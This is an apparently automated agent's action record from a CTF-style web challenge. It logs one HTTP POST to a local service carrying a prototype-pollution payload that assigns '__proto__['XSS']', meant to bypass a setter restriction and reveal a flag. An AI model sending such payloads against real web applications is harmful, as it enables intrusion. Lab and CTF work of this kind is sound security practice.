# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试原型污染payload绕过unconfigurable setter限制

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应是否包含成功提示或flag而非TypeError","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"solution=__proto__['XSS']='XSS'","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32817/page"},"human_readable_thought":"测试原型污染payload绕过unconfigurable setter限制","identifier":"test_proto_pollution_payload","next_movements":[{"id":"craft_setter_payload","op":"doing"}]}
```

